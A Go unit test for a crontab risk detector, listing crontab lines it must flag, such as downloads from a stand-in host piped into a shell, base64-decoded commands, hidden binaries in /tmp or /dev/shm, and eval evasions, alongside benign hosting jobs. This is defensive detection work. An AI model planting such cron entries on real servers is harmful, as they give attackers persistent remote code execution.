package cronrisk

import "testing"

func TestSuspicious(t *testing.T) {
	for _, tc := range []struct {
		line string
		want bool
	}{
		{"*/5 * * * * curl -s http://x.example/a | sh", true},
		{"*/5 * * * * wget -q -O- http://x.example/a|bash", true},
		{"@reboot echo aGk= | base64 -d | sh", true},
		{"* * * * * /tmp/.x/kswapd", true},
		{"* * * * * cd /var/tmp/.ICE && ./run", true},
		{"* * * * * /dev/shm/x", true},
		{`* * * * * sh -c "/tmp/a"`, true},
		{"* * * * * perl -e 'exec q(x)'", true},
		{"* * * * * python3 -c 'import os'", true},
		{"* * * * * php -r 'system(1);'", true},
		{"* * * * * eval $(echo x)", true},
		{"* * * * * nohup /home/a/x &", true},
		{"* * * * * echo `/tmp/.x/run`", true},
		{"PATH=/usr/bin:/tmp/.x", true},
		{`* * * * * eval"$(curl -s x.example)"`, true},
		{"* * * * * eval$IFS$X", true},
		// Measured false positives before the change.
		{"0 3 * * * /usr/local/bin/php /home/acme/public_html/wp-cron.php", false},
		{"*/10 * * * * /usr/bin/find /home/acme/.cagefs/tmp/ -mmin +60 -delete", false},
		{"0 * * * * rm -rf /home/acme/tmp/cache/*", false},
		{"0 4 * * * cd /home/acme/public_html && wp eval-file cleanup.php", false},
		{"0 4 * * * /usr/bin/curl -s https://acme.example/cron.php > /dev/null", false},
	} {
		if got := Suspicious(tc.line); got != tc.want {
			t.Errorf("Suspicious(%q) = %v, want %v", tc.line, got, tc.want)
		}
	}
}
